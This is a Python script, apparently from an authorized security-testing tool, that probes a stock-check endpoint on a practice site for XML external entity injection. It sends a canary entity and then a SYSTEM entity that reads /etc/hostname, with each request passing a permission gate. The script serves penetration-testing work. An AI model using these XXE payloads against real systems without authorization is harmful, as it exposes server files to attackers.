"""Second XXE slot: the same stock-check XML, entity in <storeId>.

The productId slot answered "Product ID must be a number" for an internal
entity (proof the parser expands entities) and "Store ID could not be parsed"
for a SYSTEM entity (proof external resolution does not reach the value). The
declared exploit places the entity in storeId instead, so this asks the same
two questions there: literal first, then /etc/hostname.
"""
from __future__ import annotations

import json
import sys
import urllib.error
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
from app import mutation  # noqa: E402

UA = "Udjat/1.2 (authorized verifier; two gated requests)"
URL = "https://ginandjuice.shop/catalog/product/stock"
CANARY = "UDJATSTORECANARY7291"


def payload(value_xml: str) -> bytes:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        f'<!DOCTYPE stockCheck [<!ENTITY udjat {value_xml}>]>\n'
        "<stockCheck><productId>1</productId><storeId>&udjat;</storeId></stockCheck>\n"
    ).encode()


def send(body: bytes, reason: str) -> tuple[int | None, str]:
    if not mutation.permit("POST", URL, body, reason):
        raise SystemExit("refused by the mutation gate")
    req = urllib.request.Request(
        URL, data=body, method="POST",
        headers={"Content-Type": "application/xml", "User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=25) as resp:
            return resp.status, resp.read(4000).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read(4000).decode("utf-8", "replace")


report = {}
for label, value, reason in (
        ("literal", f'"{CANARY}"',
         "XXE storeId diagnostic: literal DOCTYPE entity, no file access"),
        ("file", 'SYSTEM "file:///etc/hostname"',
         "XXE storeId: read /etc/hostname through a SYSTEM entity")):
    status, body = send(payload(value), reason)
    report[label] = {"status": status, "len": len(body), "body": body[:400]}
    print(label, status, len(body), repr(body[:200]))

Path("labs/real-world/gj-r12/xxe-store-report.json").write_text(
    json.dumps(report, indent=2), encoding="utf-8")
